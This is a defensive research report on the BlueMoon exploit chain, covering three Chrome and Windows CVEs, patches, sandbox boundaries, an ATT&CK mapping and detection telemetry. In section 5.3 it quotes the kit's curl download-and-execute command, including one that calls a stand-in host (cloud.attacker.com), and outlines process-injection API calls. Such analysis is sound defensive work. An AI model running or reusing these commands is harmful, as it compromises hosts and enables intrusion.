# BlueMoon Chrome-to-Windows exploit chain: research report

Dec 25, 2026 · @Rohit

## Document details

| Field | Value |
| --- | --- |
| Author | Rohit |
| Date submitted | 2026-12-25 |
| Version | 1.1 |
| Repository | [GitHub Repository Link](https://github.com/r0hna/bluemoon-research) |
| Scope | Research and defensive analysis only, in a lab virtual machine. No exploit was developed or run. |

## 1. Executive summary

BlueMoon is an exploit kit used by cyber-espionage groups. It leveraged vulnerabilities in Microsoft Windows and the Google Chrome browser.
Malicious actors leverage the gap between the open-source V8 commits and the Chrome stable release. Old or unsupported Windows builds also gave them a way to target such users.
It is a combination of three CVEs. It starts when the victim opens a malicious URL, which gives memory access in Chrome, then escapes the V8 sandbox and gets kernel-level access in Windows.


**What each CVE does**:
- `CVE-2026-85046`: A type-confusion flaw in Chrome’s V8 JavaScript engine that provides arbitrary memory access inside the V8 sandbox.
- `CVE-2026-87491`: A V8 sandbox escape that corrupts WebAssembly metadata to run embedded shellcode.
- `CVE-2026-85880`: A heap-based buffer overflow in Windows ALPC that allows local privilege escalation in older Windows builds.


**Key findings:**
- According to the researchers, the BlueMoon developers take advantage of the delay between public Chromium fixes and stable Chrome releases. They reverse-engineer public code changes and create exploits to target browser users. (Reported, s1)
- The first observed cluster using BlueMoon was the China-aligned threat actor TA412, followed by several other espionage groups (mostly China-linked, but not necessarily only China). (Reported, p1)
- Proofpoint identified four espionage-motivated threat actors using this new exploit kit, which chains Chrome and Windows vulnerabilities. Proofpoint is tracking this exploit kit as BlueMoon. (Reported, p1)
- Both V8 vulnerabilities were already known and fixed in the public Chromium source code, but remained unpatched in the latest stable release of Chrome and Chromium-based browsers. (Reported, p1)
- Proofpoint found several indicators of AI-assisted development, but no single artifact conclusively confirms it. (Reported, p1)

**Top recommendations:**
- <u>Update browsers</u>: Update Chrome to 153.0.8010.36 or later and Microsoft Edge to 153.0.4234.32 or later on every Windows host, force a relaunch, and check the running version. (Inferred, from c2; m3; c4)
- <u>Update Windows</u>: Install the September 8, 2026 or later security updates, and upgrade old builds that have no published fix. (Confirmed, m2; Inferred)
- <u>Fixes roll out slowly</u>: Chromium-based browsers release fixes in stages, so users stay exposed until their browser updates and restarts. (Inferred, from c4)
- <u>Detection opportunity</u>: By default, successful exploitation starts `cmd.exe` and uses `curl` to write an executable to `%TEMP%` and execute it. This allows multiple high-signal detection opportunities. (Reported, p1; v1)

## 2. Scope, safety and methodology

### 2.1 Scope

**What is in scope:**
- A controlled, safe lab environment to understand the BlueMoon kit.
- Understand the three CVEs (BlueMoon kit).
- How the attackers chain these vulnerabilities.
- Detection and mitigation to minimize the risk.

**What is out of scope:**
- Exploit development.
- Performing privilege escalation on unauthorized servers.
- Sandbox escape.
- Creating payloads, or performing real system attacks.

### 2.2 Safety boundaries

- All work was done in a virtual machine (QEMU/virt-manager). The VM used a NAT network, so it had internet access.
- No public websites, third-party systems or production users were tested.
- No malware, persistence, credential theft, payload execution or working exploit was built or run.
- No code from the third-party reference repository was run. Only its README and file list were read.

### 2.3 Methodology

This research includes understanding the underlying root cause of the vulnerabilities, their severity and attack surface. At the end, I have discussed the detection methods and mitigations, with the provided tools and techniques.

### 2.4 Confidence labels

Every major claim in this report carries one of these labels.

| Label | Meaning |
| --- | --- |
| Confirmed | Stated by the vendor or visible in the patch |
| Reported | Stated by credible primary/secondary research |
| Reproduced | Observed by the author in the lab |
| Inferred | The author’s reasoning from the facts above |
| Unknown | Not public, or could not be verified |

## 3. Background

The BlueMoon research was published on September 9, 2026. The three CVEs were published between September 3 and September 9. [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/once-bluemoon-multiple-state-aligned-threat-actors-rapidly-adopt-novel-exploit) represented its research to the public as "BlueMoon". On the other hand, [Volexity](https://www.volexity.com/blog/2026/09/09/mind-the-patch-gap-multiple-chinese-threat-actors-chain-0-day-exploits-in-chrome-windows/) disclosed the first part of its "Mind the (Patch) Gap" research on the same date, followed by two other parts (v2, v3) on September 21 and October 16.

Volexity’s Network Security Monitoring (NSM) service detected a spear phishing email attack from the Chinese threat actor (UTA0560) on September 1, 2026 that targeted customers at multiple non-governmental organizations (NGOs). (Reported, v1)

The email contains a message that encourages victims to click or open the link, which is from a US based university. The link carries out a Cross-Site Scripting (XSS) attack on that website. The XSS attack redirects the victim to infrastructure controlled by the malicious actor, where they can carry out multi-stage chain attacks. (Reported, v1)

Email telemetry analysis done at Volexity shows that another Chinese threat actor, JungleBamboo (also known as TA412), was using the same exploit chain against different targets. (Reported, v1)

The BlueMoon developers take advantage of the delay between public Chromium fixes and stable Chrome releases, reverse-engineer public code changes, and create exploits to target downstream browser users. (Reported, s1)

Attackers exploited CVE-2026-85880 as a classic zero-day. Proofpoint suspects it has been leveraged since 2025 and repackaged in the BlueMoon kit (Reported, s1). But the Proofpoint report itself only says the DLL was compiled in 2025 and was probably repackaged into BlueMoon, so the use since 2025 is not established (Reported, p1).

**The patch gap:** Both V8 vulnerabilities were already known and fixed in the public Chromium source code, but remained unpatched in the latest stable release of Chrome and Chromium-based browsers. Chromium-based browsers are rolling out fixes in stages, so unpatched users stay exposed until their specific browser updates and restarts.


**Timeline of the BlueMoon kit:**

| Date | Event | Source | Verification Label |
| --- | --- | --- | --- |
| 2026-08-04 | `CVE-2026-85046` (type confusion in V8) reported to Google | Chrome Releases Blog (Sep 3, 2026) | Confirmed |
| 2026-08-06 | `CVE-2026-87491` (out-of-bounds write in V8) reported to Google | Chrome Releases Blog (Sep 8, 2026) | Confirmed |
| 2026-08-07 | Upstream Chromium source-code commit fixes `CVE-2026-85046` (opening the "patch-gap" window) |	Proofpoint Threat Insight (Sep 9, 2026) |	Reported |
| 2026-08-11 | Upstream V8 commit fixes `CVE-2026-87491` | V8 commit 36079c36 (c6) | Confirmed |
| 2026-08-28 |	First observed in-the-wild deployment of BlueMoon by China-aligned actor TA412	| Proofpoint Threat Insight (Sep 9, 2026) | Reported |
| 2026-09-02 |	Secondary campaigns observed by UNK_LateNight and UNK_DoubleCheck deploying BlueMoon |Proofpoint Threat Insight (Sep 9, 2026) |	Reported |
| 2026-09-03 |	Google releases Chrome Stable 152.0.7977.82/.83 patching `CVE-2026-85046`	 |Chrome Releases Blog (Sep 3, 2026)	 |Confirmed |
| 2026-09-08	 |Google releases Chrome 153 (153.0.8010.36/.37) patching `CVE-2026-87491`	 |Chrome Releases Blog (Sep 8, 2026)	 |Confirmed |
| 2026-09-08	 |Microsoft releases Patch Tuesday fix for Windows ALPC EoP vulnerability `CVE-2026-85880` |	Microsoft Security Response Center (MSRC) |	Confirmed |
| 2026-09-09 | Public disclosure of the BlueMoon exploit chain and multi-actor campaigns | Proofpoint Threat Insight (Sep 9, 2026) | Reported |

## 4. Vulnerability analysis

### 4.1 CVE-2026-85046: V8 type confusion

| Field | Value | Source | Label |
| --- | --- | --- | --- |
| Component | Google Chrome, V8 JavaScript engine; the fix changes V8's optimising compilers, TurboFan and Maglev | c1; cve1; c5 | Confirmed |
| Bug class (CWE) | Type confusion, CWE-843 | cve1; k1 | Confirmed |
| CVSS score and vector | 8.8 High, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, scored by CISA-ADP (Google's record gives no CVSS). Chromium severity: High. Tenable shows the same score without naming its source (t1) | cve1; c1; t1 | Confirmed (Reported for t1) |
| Affected versions | Google Chrome before 152.0.7977.82 (no lower bound given); CISA warns other Chromium-based browsers such as Edge and Opera may be affected | cve1; k1 | Confirmed |
| Fixed version / commit | Chrome 152.0.7977.82 (Linux) and 152.0.7977.82/.83 (Windows, Mac); V8 commit [e0562d87](https://github.com/v8/v8/commit/e0562d87ad9c17042b581582c99237d798572e67), Chromium issue 542403045; Edge 152.0.4191.62 | c1; c5; m5; m3 | Confirmed |
| Date fixed | Upstream V8: 2026-08-07. Chrome stable: 2026-09-03. Edge: 2026-09-02 | c5; c1; m5 | Confirmed |
| Exploited in the wild | Yes. Google says it is aware an exploit exists in the wild. CISA KEV: added 2026-09-04, due 2026-09-18 | c1; k1 | Confirmed |

**Root cause.** V8's optimising compilers can replace a call to `Array.prototype.sort` with faster inlined code (Confirmed, c5). When a call site had seen arrays with different internal storage layouts ("elements kinds"), the compiler merged them into one combined kind that no single array actually had (Confirmed, c5). Because sorting calls a comparator function that the page supplies, that function could change the array's storage layout during the sort while still passing the compiler's check, so the inlined code could write values back in a layout the array no longer had: a type confusion (Confirmed, c5). The patch makes both compilers inline the sort only when all arrays seen at the call site share one elements kind, and otherwise fall back to the normal built-in function; it also adds a regression test named after the bug, `regress-crbug-542403045.js` (Confirmed, c5).

**What the attacker gains.** Google says a crafted HTML page could run arbitrary code inside the sandbox (Confirmed, cve1). Volexity says that, in this chain, it gave arbitrary memory read/write inside the V8 sandbox, which is why a second bug was needed (Reported, v1; s1). Proofpoint describes the result as remote code execution in the renderer (Reported, p1); see 5.8 for the wording difference.

**Prerequisites.** The victim opens an attacker-controlled page in Chrome older than 152.0.7977.82, or in another Chromium-based browser without the fix (Confirmed, cve1; k1). The attack takes place over the network; no privileges are needed, but user interaction is required (Confirmed, cve1). The BlueMoon loader only continued for Chrome on Windows, and the kit was written to work across Chrome 151.x point releases (Reported, v1).

**Relevant mitigations.** Updating and relaunching Chrome (Confirmed, c1; c4). The V8 sandbox is designed to contain exactly this kind of in-heap memory corruption, which is why the attackers needed a second bug (Confirmed, d1; d2; Inferred). Site Isolation does not help, because the bug is used inside the attacker's own site's renderer (Inferred, d4).

### 4.2 CVE-2026-87491: V8 sandbox escape

| Field | Value | Source | Label |
| --- | --- | --- | --- |
| Component | Google Chrome, V8; the upstream fix changes V8's WebAssembly built-in `WasmGetOwnProperty` | cve2; c6 | Confirmed |
| Bug class (CWE) | Vendor: out-of-bounds write, CWE-787 (Google CNA and CISA KEV). Researchers: V8 sandbox escape (p1; s1) or WebAssembly defect (v1) | cve2; k1; p1; v1; s1 | Confirmed (vendor class); Reported (researcher) |
| CVSS score and vector | 8.8 High, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, scored by CISA-ADP (Google's record gives no CVSS). Chromium severity: Medium | cve2; c2 | Confirmed |
| Affected versions | Google Chrome before 153.0.8010.36 (no lower bound given); other Chromium-based browsers may be affected | cve2; k1 | Confirmed |
| Fixed version / commit | Chrome 153.0.8010.36 (Linux) and 153.0.8010.36/.37 (Windows, Mac), the Chrome 153 major release with 230 security fixes; V8 commit [36079c36](https://github.com/v8/v8/commit/36079c36283aaf3d0cee0797e46ddc278988f7f2), Chromium issue 543557673. Edge: 153.0.4234.32 per Microsoft's Security Update Guide (the Edge release notes say 152.0.4191.66) | c2; c6; cve2; m3; m5 | Confirmed |
| Date fixed | Upstream V8: 2026-08-11. Chrome stable: 2026-09-08 | c6; c2 | Confirmed |
| Exploited in the wild | Yes. Google says it is aware an exploit exists in the wild. CISA KEV: added 2026-09-09, due 2026-09-23 | c2; k1 | Confirmed |

**Root cause.** Google's record only describes an out-of-bounds write in V8 that allows code execution inside the sandbox (Confirmed, cve2). The fix commit is titled "Fix side effects of WasmGetOwnProperty builtin"; its message says this WebAssembly built-in is meant to have no side effects, so it must not call JavaScript getter functions, and the fix stops it from doing so (Confirmed, c6). The `[wasm][sandbox]` tag places the bug in V8's WebAssembly code and marks it as relevant to the V8 sandbox, which matches the researchers' description of its role as the sandbox-escape stage (Confirmed, c6; Inferred). The CVE record does not link this commit; it was matched through the `Fixed: 543557673` line, which is the Chromium issue listed for this CVE (Confirmed, c6; cve2). The full patch diff is saved in `evidence/lab/logs/A2_87491_diff.patch`. The Hacker News reports Proofpoint saying Google assigned a CVE even though it does not usually do so for V8 sandbox escapes; this statement was not found in p1 (Reported, s3).

**What the attacker gains.** According to the researchers, a way out of the V8 sandbox into the rest of the renderer process (Reported, p1; v1). The attacker is still inside Chrome's OS-level renderer sandbox at this point (Confirmed, d3; Inferred).

**What it needs from stage 1.** Memory read/write inside the V8 sandbox from CVE-2026-85046 (Reported, v1). The V8 sandbox design assumes an attacker can already corrupt any memory inside the sandbox and treats getting out as a separate bug (Confirmed, d2), so this stage depends on stage 1 (Inferred).

**Relevant mitigations.** Chrome 153.0.8010.36 or later; Edge 153.0.4234.32 or later as the safe browser versions (Confirmed, c2; m3; Inferred choice). The V8 team says the sandbox still has issues to resolve before it is a strong security boundary (Confirmed, d1), so the OS-level renderer sandbox remains the main barrier after this stage (Inferred).

### 4.3 CVE-2026-85880: Windows ALPC privilege escalation

| Field | Value | Source | Label |
| --- | --- | --- | --- |
| Component | Windows Advanced Local Procedure Call (ALPC), the kernel's local message-passing facility. Researchers call it a Windows kernel bug | m1; cve3; m7; p1; v1 | Confirmed (ALPC); Reported (kernel wording) |
| Bug class (CWE) | Heap-based buffer overflow (CWE-122) and use of an uninitialized resource (CWE-908) | m1; cve3; k1 | Confirmed |
| CVSS score and vector | 7.8 High (temporal 7.2), `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H/E:F/RL:O/RC:C`, scored by Microsoft. Severity: Important; impact: Elevation of Privilege | m1 | Confirmed |
| Affected Windows versions | Windows 10 1607, 1809, 21H2 and 22H2 (ESU); Windows Server 2012 and 2012 R2 (ESU), 2016, 2019 and 2022, including Server Core. No Windows 11 or Server 2025 product is listed. The kit targets builds 17763, 19041–19045, 20348 and 22000 | m2; cve3; p1; v1 | Confirmed (Microsoft list); Reported (kit targets) |
| Fix (KB per version, fixed OS build) | See the table below | m2; m4 | Confirmed |
| Date fixed | 2026-09-08 (Patch Tuesday) | m1; cve3 | Confirmed |
| Exploited in the wild | Yes: Microsoft marks it "Exploitation Detected" (Exploited: Yes; Publicly disclosed: No). CISA KEV: added 2026-09-08, due 2026-09-22 | m1; k1 | Confirmed |

**Fixed builds for CVE-2026-85880 (all released 2026-09-08) (Confirmed, m2; m4):**

| Product | KB | Fixed OS build |
| --- | --- | --- |
| Windows 10 1607 / Windows Server 2016 | KB5123099 | 10.0.14393.9512 |
| Windows 10 1809 / Windows Server 2019 | KB5122876 | 10.0.17763.9245 |
| Windows 10 21H2 | KB5122878 | 10.0.19044.7725 |
| Windows 10 22H2 (ESU) | KB5122878 | 10.0.19045.7725 |
| Windows Server 2022 | KB5122882 | 10.0.20348.5622 |
| Windows Server 2012 (ESU, monthly rollup) | KB5123065 | 6.2.9200.26349 |
| Windows Server 2012 R2 (ESU, monthly rollup) | KB5123066 | 6.3.9600.23398 |

**Root cause.** Microsoft only publishes that the flaw is a heap-based buffer overflow and use of an uninitialized resource in ALPC; it names no function and gives no patch description (Confirmed, m1). Volexity names the vulnerable kernel function as `RtlpCreateServerAcl` (Reported, v1), and Proofpoint describes the exploit as based on ALPC and the Windows Notification Facility (WNF) (Reported, p1). Whether `RtlpCreateServerAcl` is the function Microsoft patched cannot be confirmed without comparing the update binaries (Unknown; see 8).

**What the attacker gains.** Microsoft says an attacker who can already run code in a low-privilege AppContainer could escape that sandbox locally, without user interaction (Confirmed, m1). Proofpoint says the exploit gave kernel read/write and turned on SeDebugPrivilege in the renderer's token (Reported, p1). Volexity says it raised the privileges of the calling process, which let the chain escape Chrome's renderer sandbox and inject code into the browser process (Reported, v1). Tenable says success gives SYSTEM privileges (Reported, t2), but neither Proofpoint nor Volexity says BlueMoon obtained a SYSTEM token (Unknown).

**What it needs from the earlier stages.** Code running inside the Chrome renderer from stages 1 and 2 (Reported, v1). A Windows build on the kit's target list, checked by the recon stage, and a process that is not already elevated (Reported, p1; v1). The CVSS vector matches: local attack, low privileges, no user interaction (Confirmed, m1).

**Relevant mitigations.** The 8 September 2026 security updates (Confirmed, m2). Moving off builds that Microsoft no longer lists (Inferred). Memory integrity (HVCI) only lets validated code run in kernel mode (Confirmed, m8), but no source shows whether it blocks this exploit (Unknown). From Windows 11 24H2, several system APIs no longer hand kernel addresses to callers without SeDebugPrivilege (Reported, x1); the kit did not target any Windows 11 build after 21H2 anyway (Reported, v1).

**Version mismatch.** Microsoft's affected list and the kit's target list only partly overlap (Confirmed, m2; Reported, p1; v1). Builds 19041 (Windows 10 2004), 19042 (20H2), 19043 (21H1) and 22000 (Windows 11 21H2) are targeted by the kit but are not on Microsoft's list, so no fix is published for them. The most likely reason is that these releases are out of servicing; Microsoft's advisory does not say so (Inferred). These hosts should be treated as vulnerable and upgraded. Windows 10 22H2 is listed only under Extended Security Updates (ESU), because Windows 10 reached end of support on 14 October 2025 (Confirmed, m2; m12). In the other direction, Microsoft lists Windows 10 1607 and Server 2012, 2012 R2 and 2016 as affected even though the kit does not target them (Confirmed, m2; Reported, p1). Windows 11 and Server 2025 did get their own September 2026 cumulative updates, but Microsoft does not list them for this CVE (Reported, me1; Confirmed, m2). CSO Online names only Windows 10 22H2 and Windows 11 21H2 (Reported, s4).

## 5. Exploit chain and security boundaries

### 5.1 Chain diagram

![BlueMoon attack chain diagram](./evidence/diagrams/attack-chain.png)

>Diagram of the attack chain as reported by the sources. It was not reproduced in the lab.

### 5.2 Security boundaries

| Boundary | What it protects | Attacker had before | Attacker had after | Crossed by | Label |
| --- | --- | --- | --- | --- | --- |
| Human / social boundary | Prevents untrusted content from reaching the browser without user consent | Attacker leveraged an XSS vulnerability on a trusted domain and crafted phishing emails (targeted at NGOs) | User clicks the link → browser loads the trusted website → victims are redirected to a malicious server | Phishing lure (`p1`, `v1`) | Reported |
| JavaScript memory safety | Stops JS code from accessing memory outside its own objects | Normal JS execution — no memory access beyond what the language allows | Arbitrary read/write within the V8 heap cage (addrof + fakeobj primitives) | CVE-2026-85046 — TurboFan JIT type confusion via `Array.fill()` mid-sort (`p1`) | Reported |
| V8 sandbox (the inner wall) | Keeps V8 memory corruption inside the sandbox, away from the rest of the renderer process | Code running inside the sandbox with heap-level read/write | Native shellcode execution outside the V8 sandbox (WASM function bodies overwritten with shellcode from payload `p1`) | CVE-2026-87491 — WebAssembly module metadata corruption (`p1`) | Reported |
| Windows kernel / privilege boundary | Keeps a sandboxed renderer process from reading/writing kernel memory or controlling other processes | Code executing in a low-privilege Chrome renderer (Untrusted integrity) | Kernel read/write + SeDebugPrivilege in the renderer token (`p1`) | CVE-2026-85880 — ALPC/WNF heap overflow in RtlpCreateServerAcl (`p1`, `v1`) | Reported |
| Process boundary (child → parent Chrome process) | Prevents a compromised renderer from injecting code into the parent Chrome process | SeDebugPrivilege enabled, but still inside the renderer process | CreateProcessA stub injected into the parent Chrome broker → arbitrary command execution (typically curl download of second-stage payload) | `pp` shellcode (position-independent, process-injection launcher) (`p1`) | Reported |

### 5.3 Boundary details

**Human / social boundary:**

- <u>Conceptual</u>: A browser does not open a URL without user consent and action. The browser's navigation model assumes that any loaded page was chosen by the user.
- <u>Implementation</u>: The user must click the link; the email does not auto-open it. The click is the event that hands the URL to the default browser.
To block the XSS attacks, websites use output encoding and CSP. HttpOnly only stops scripts from reading the cookies.
- <u>What crossing it requires</u>: A human must click a link (or type a URL). No CVE, no code exploit, no memory corruption — just social engineering. In BlueMoon: a phishing email to NGOs with a donation theme; the victim clicks; the email client hands the URL to the browser; the malicious page loads. That single URL click is the boundary crossing. (Reported, v1)
- <u>Label</u>: Inferred (design); Reported (BlueMoon use).

**JavaScript memory safety (V8 heap):**

- <u>Conceptual</u>: Normal JS code can only use its own objects; it cannot touch any other memory in the V8 heap. In simple words, JS code gets the key of its own locker, not the keys of the whole room (Inferred).
- <u>Implementation</u>: TurboFan and Maglev make the code faster by assuming which type of array they will get. In CVE-2026-85046, the array changes in the middle of the sort, so the assumption becomes wrong and V8 treats one type of data as another (Confirmed, c5).
- <u>What crossing it requires</u>: A type confusion bug in V8. In BlueMoon's terms: CVE-2026-85046 gives the attacker full read/write inside the cage, but the cage itself still holds — the attacker is a god inside the room, not outside the building (Reported, p1; v1).
- <u>Label</u>: Inferred (design); Reported (BlueMoon use).

**V8 sandbox:**

- <u>Conceptual</u>: an in-process software "cage" around V8's heap. It assumes an attacker who finds a V8 bug can corrupt anything inside the heap, and tries to stop that corruption from spreading to the rest of the renderer process (Confirmed, d1; d2).
- <u>Implementation</u>: V8's heap lives in a large reserved address region. Objects inside it refer to other memory through offsets from the sandbox base (40-bit offsets for a 1 TB sandbox, d1), or through indices into pointer tables kept outside the sandbox (an External Pointer Table for objects owned by the embedder and a Code Pointer Table for machine code). Sensitive objects such as bytecode and JIT metadata live in a separate "trusted space" (Confirmed, d2). It needs a 64-bit build, is a build-time option, and is on by default in 64-bit Chrome on several platforms (Confirmed, d1; d2). It aims to stop writes outside the sandbox, not reads (Confirmed, d2).
- <u>What crossing it requires</u>: a second, separate bug, which V8 calls a sandbox bypass (Confirmed, d1). In BlueMoon this was CVE-2026-87491 (Reported, p1; v1). It corrupts the WebAssembly module metadata and overwrites compiled function bodies with the shellcode from payload `p1` (Reported, p1). I did not verify this in the lab.
- <u>Label</u>: Confirmed (design); Reported (BlueMoon use).

**Windows kernel / privilege boundary**

- <u>Conceptual</u>: Windows stops lower-integrity processes from writing to higher-integrity objects and keeps kernel memory out of reach of user-mode code, so a sandboxed process cannot simply give itself more rights (Confirmed, m6).
- <u>Implementation</u>: Mandatory Integrity Control is checked before the normal access list, so a low-integrity process cannot write to a medium-integrity object even if the object's DACL would allow it (Confirmed, m6). Integrity levels appear in logs as SIDs from S-1-16-0 (Untrusted) to S-1-16-16384 (System) (Confirmed, m10). ALPC is a kernel message-passing facility used by system services and as the transport for local RPC, so it is kernel attack surface that sandboxed code can reach (Confirmed, m7; Inferred). Memory integrity (HVCI) is on by default on many new Windows 11 devices (Confirmed, m8).
- <u>What crossing it requires</u>: a kernel bug that the sandboxed process can reach. Here it was CVE-2026-85880, run only on listed builds (Reported, p1; v1).
- <u>Label</u>: Confirmed (design: m6; m7; m8); Reported (BlueMoon use).

**Process boundary (child → parent Chrome process)**

- <u>Conceptual</u>: The renderer is a locked-down child process that cannot spawn processes on its own (Confirmed, d3). Such operations must be done by the parent (browser broker). Even after escaping the V8 sandbox and gaining SeDebugPrivilege, the renderer still can't just run curl.exe — it needs to get the broker to do it for it (Inferred).
- <u>Implementation</u>: The `pp` payload is a small position-independent shellcode blob that acts as a process-injection launcher (Reported, p1). It is the final stage in the chain and requires the SeDebugPrivilege given by payload `p2` (Reported, v1). The shellcode locates the browser's parent (broker) process, opens it with full access via OpenProcess, allocates executable memory in the target, writes a small CreateProcessA stub and command line into that memory, and starts a remote thread (Reported, p1).
The stub executes an operator-specified command outside the renderer sandbox; by default this is: `curl -sS -o "%TEMP%\msgbox.exe" "<exeUrl>" && "%TEMP%\msgbox.exe"`

>The download URL is constructed via the `exeUrl` configuration variable; when unset, it defaults to `msgbox.exe` relative to the current page (Reported, p1). In UTA0560's campaign, the observed command was `cmd.exe /c curl -f -sS -o "%TEMP%\msgbox.exe" "https://cloud.attacker.com/<path>/msgbox.exe" && "%TEMP%\msgbox.exe"` (Reported, v1; real domain replaced by me). From this point, everything runs inside the legitimate Chrome broker process — indistinguishable from normal Chrome child-process activity except for the command line (Reported, v1). The resulting process tree (chrome.exe → cmd.exe → curl.exe → msgbox.exe) is distinctive and suspicious (Reported, p1), and because exeUrl is attacker-controlled at runtime, this behaviour is more durable than any single domain or hash (Inferred). Different threat actors modified the final command: UNK_QuietRacket replaced the default with a DLL-sideloading pair (`GfExperienceService64.exe` and `GFExperienceUpdate.dll`) downloaded from a Cloudflare Worker or actor-controlled domain (Reported, p1).

- <u>What crossing it requires</u>: The renderer needs SeDebugPrivilege (granted by CVE-2026-85880) to bypass the integrity-level and handle-access checks that normally prevent a child from opening its parent. With that privilege:

    - `pp` shellcode calls `OpenProcess(parent_pid, PROCESS_ALL_ACCESS)` — succeeds because `SeDebugPrivilege` overrides the IL check.
    - `VirtualAllocEx` allocates executable memory in the broker.
    - `WriteProcessMemory` writes a small stub (calls CreateProcessA).
    - CreateRemoteThread starts the stub in the broker.
    - The broker process (now running attacker code) calls: `curl -sS -o "%TEMP%\msgbox.exe" "<exeUrl>" && "%TEMP%\msgbox.exe"`
- <u>Label</u>: Confirmed (design: d3); Reported (BlueMoon use).

### 5.4 Stage-to-stage requirements

BlueMoon works like a chain: every stage depends on the one before it. If one stage fails, the next one does not get what it needs (Reported, v1).

| Stage | What it needs | What it gives to the next stage |
| --- | --- | --- |
| CVE-2026-85046 | User clicks the link and opens the page in unpatched Chrome on Windows | Read/write access inside the V8 sandbox |
| CVE-2026-87491 | The read/write access from stage 1 | Attacker code runs in the renderer, outside the V8 sandbox |
| CVE-2026-85880 | Code running in the renderer, and an old Windows build from the target list | Kernel read/write and `SeDebugPrivilege` |
| Process injection (`pp`) | `SeDebugPrivilege` from stage 3 | The `curl` command runs from the browser process |

### 5.5 How mitigations affect the threat model

- <u>Site Isolation</u>: puts different sites in different renderer processes and has the browser enforce per-site data access, which defends against a compromised renderer stealing other sites' data and against Spectre-style attacks (Confirmed, d4; d5). It is a cross-site data boundary, not an OS privilege boundary, so BlueMoon did not need to defeat it: the chain went down into the kernel rather than sideways into another site, and once the browser process was injected, every site's data in that browser was exposed (Inferred).
- <u>Renderer sandbox</u>: worked as designed up to a point, because it forced the attackers to use a third, kernel-level bug (Inferred, d3). The job object's no-child-process rule explains why the visible cmd and curl activity came from the browser process and not the renderer (Confirmed, d3; Inferred). The Win32k lockdown did not help, because the bug was in ALPC, not Win32k (Inferred, m1; d3).
- <u>V8 sandbox</u>: forced a second V8 bug (CVE-2026-87491) to get from heap corruption to code running in the renderer (Inferred, d1; v1). The V8 team itself says it is not yet a strong security boundary (Confirmed, d1).
- <u>Windows mitigations (integrity levels, patch level)</u>: integrity levels meant the Untrusted renderer needed a kernel bug to gain rights (Confirmed, m6; Inferred). Patch level decided the outcome: the kit only ran its kernel stage on listed older builds and rejected anything above build 22000 (Reported, v1), so a patched or newer Windows stops the published chain inside the renderer even if Chrome is unpatched (Inferred). The kit's build list does not prove that newer Windows is immune to CVE-2026-85880; patch status must come from Microsoft (Inferred, m2). HVCI and the 24H2 kernel-address restriction raise the cost of kernel exploits, but their effect on this exploit is untested (Unknown, m8; x1).
- <u>Browser auto-update</u>: Only helps after the fix ships and the browser restarts; during the patch gap there was nothing to install (Confirmed, c4; Inferred).

### 5.6 MITRE ATT&CK mapping

Neither Proofpoint nor Volexity published an ATT&CK mapping (Reported, p1; v1). Technique IDs and names below were checked against the MITRE ATT&CK Enterprise list (Reported, a1); the mapping to BlueMoon behaviour is the author's (Inferred).

| Stage | Technique ID | Technique name | Label |
| --- | --- | --- | --- |
| Delivery | T1566.002 | Phishing: Spearphishing Link | Inferred |
| Delivery | T1204.001 | User Execution: Malicious Link | Inferred |
| Browser exploit | T1189 | Drive-by Compromise | Inferred |
| Browser exploit | T1203 | Exploitation for Client Execution | Inferred |
| Host fingerprinting | T1082 | System Information Discovery | Inferred |
| In-memory loading of recon and kernel stages | T1620 | Reflective Code Loading | Inferred |
| Privilege escalation | T1068 | Exploitation for Privilege Escalation | Inferred |
| Privilege escalation (`SeDebugPrivilege` in token) | T1134 | Access Token Manipulation | Inferred |
| Browser-process injection | T1055 | Process Injection | Inferred |
| Download and execute | T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Inferred |
| Download and execute | T1105 | Ingress Tool Transfer | Inferred |
| Payload persistence | T1053.005 | Scheduled Task/Job: Scheduled Task | Inferred |
| Payload persistence and collection (LONGTALE / GemStone) | T1176.001 | Software Extensions: Browser Extensions | Inferred |
| Payload loading (`wsc.dll`, `ShadowPad`, `UNK_QuietRacket`) | T1574.001 | Hijack Execution Flow: DLL | Inferred |

### 5.7 Observed behaviour to telemetry

| Behaviour (stage) | Observed or reported | Telemetry opportunity | Data source | Label |
| --- | --- | --- | --- | --- |
| Spearphishing link click (delivery) | Reported: actor-specific lures linking to actor pages, a US university XSS redirect or typosquatted domains (p1; v1; v2) | Click logs for lure URLs; links to reputable domains (such as `.edu`) with script-like query strings; first-seen lookalike domains | Email gateway, URL-click logs, proxy | Reported (behaviour); Inferred (telemetry) |
| Landing page and exploit JavaScript (browser exploit) | Reported: a loading page for several seconds, then a redirect to a real site (p1); hidden iframe; loader only continues for Chrome on Windows (v1) | Emerging Threats signatures for BlueMoon loader and beacon traffic (p1); visits to newly registered domains followed by a redirect to github.com or a conference site | IDS with ET rules, proxy, DNS | Reported |
| Renderer crash or unusual child process | Reported: failed runs are retried (v1; s1); the visible child processes come from the browser process (p1; v1) | Repeated renderer crashes on one page; chrome.exe without `--type=` on its command line starting cmd or curl | Chrome crash reports; Sysmon event 1; Security event 4688 | Reported (behaviour); Inferred (crash telemetry) |
| Reflective DLL load for host fingerprinting | Reported: recon DLL loaded reflectively in chrome.exe (p1; v1); Volexity's lab demo flagged reflectively loaded DLLs and shellcode in chrome.exe (v3) | Memory scans for executable memory not backed by a file in chrome.exe; YARA rules from p1 and vt1; cross-process access from one chrome.exe into another | EDR memory scanning, memory forensics, Sysmon event 10 | Reported (behaviour); Inferred (event 10) |
| Privilege change in the renderer (SYSTEM not claimed) | Reported: kernel read/write and SeDebugPrivilege turned on in the renderer token (p1); no source claims SYSTEM | EDR token-change alerts; Windows event 4703 (user right adjusted), if audited; any process with a Chrome parent at High or System integrity | EDR, Security log (4688 Mandatory Label; 4703) | Reported (behaviour); Unknown (4703 coverage) |
| Browser process runs cmd and curl (download and execute) | Reported: chrome.exe → cmd.exe → curl.exe → `msgbox.exe` from `%TEMP%` (p1; v1) | The process tree; curl writing an .exe into `%TEMP%` or `AppData`; DNS lookups by `curl.exe` | Sysmon events 1, 11, 29, 22 and 3 | Reported |
| In-process download and COM launch (Part 2 variant) | Reported: no cmd or curl; Mark of the Web removed; launch through the Windows shell via COM (v2) | New executable written by chrome.exe to a user folder and then started; downloaded file without Mark of the Web | Sysmon events 11, 29 and 1 | Reported (behaviour); Inferred (telemetry) |
